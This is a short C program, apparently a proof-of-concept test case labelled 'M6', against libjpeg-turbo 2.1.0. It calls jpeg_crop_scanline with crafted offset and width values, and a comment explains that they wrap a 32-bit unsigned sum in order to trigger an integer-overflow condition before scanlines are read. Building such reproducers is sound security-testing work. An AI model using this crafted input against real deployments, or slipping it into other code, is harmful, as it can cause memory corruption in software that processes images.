#include <stdio.h>
#include <stdlib.h>
#include "jpeglib.h"

#ifndef ROOT_DIR
#define ROOT_DIR "/workspace"
#endif

int main(int argc, char **argv) {
    const char *path = argc > 1 ? argv[1]
                                : ROOT_DIR "/libjpeg-turbo-2.1.0/testimages/testorig.jpg";
    FILE *f = fopen(path, "rb");
    if (!f) {
        fprintf(stderr, "Failed to open %s\n", path);
        return 1;
    }

    struct jpeg_decompress_struct cinfo;
    struct jpeg_error_mgr jerr;
    cinfo.err = jpeg_std_error(&jerr);
    jpeg_create_decompress(&cinfo);
    jpeg_stdio_src(&cinfo, f);
    jpeg_read_header(&cinfo, TRUE);
    jpeg_start_decompress(&cinfo);

    /* width=0xFFFFFF10, xoffset=0x100 wraps (x + w) in 32-bit unsigned to 16 <= output_width */
    JDIMENSION x = 256, w = 4294967056U;
    jpeg_crop_scanline(&cinfo, &x, &w);
    printf("Post-crop output_width=%u (wrapped x=%u, w=%u)\n", cinfo.output_width, x, w);

    unsigned char *row = malloc((size_t)cinfo.output_width * (size_t)cinfo.output_components);
    JSAMPROW rp[1] = { row };
    while (cinfo.output_scanline < cinfo.output_height) {
        jpeg_read_scanlines(&cinfo, rp, 1);
    }

    free(row);
    jpeg_destroy_decompress(&cinfo);
    fclose(f);
    printf("M6 finished cleanly\n");
    return 0;
}
